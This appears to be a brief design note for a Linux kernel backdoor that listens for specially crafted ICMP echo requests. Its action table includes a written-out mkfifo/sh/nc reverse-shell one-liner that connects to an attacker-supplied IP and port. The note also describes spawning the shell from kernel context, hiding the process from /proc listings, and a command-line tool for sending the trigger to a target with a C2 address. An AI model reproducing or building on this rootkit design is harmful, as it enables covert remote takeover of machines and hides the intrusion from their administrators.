# BKL ICMP

- trigger: IPv4 ICMP Echo Request, type 8, code 0, linear skb
- cond: id == 0x1955, checksum == 0x1929, seq 0x14XX (XX = action code)
- checksum 0x1929 forced by 2-byte pad appended to payload, kernel strips it
- action payload goes after 8 bytes of ICMP header and 2-byte pad

actions:
- 0x01 revshell: [ipv4 4B][port u16 BE, opt. 8081] -> `f=/tmp/.f$$; rm -f $f; mkfifo $f; sh -i <$f 2>&1 | nc <ip> <port> >$f`
- 0x02..0x05 reserved (stubs)

- spawn: call_usermodehelper (GFP_ATOMIC, UMH_NO_WAIT, /bin/sh -c)
- PID hidden in on_init, children via sched_process_fork
- pid hiding: getdents64 filters /proc, direct /proc/<pid> still works

tools:
- `sudo ./target/debug/tools <dst_ip> revshell [c2_ip[:port]]`
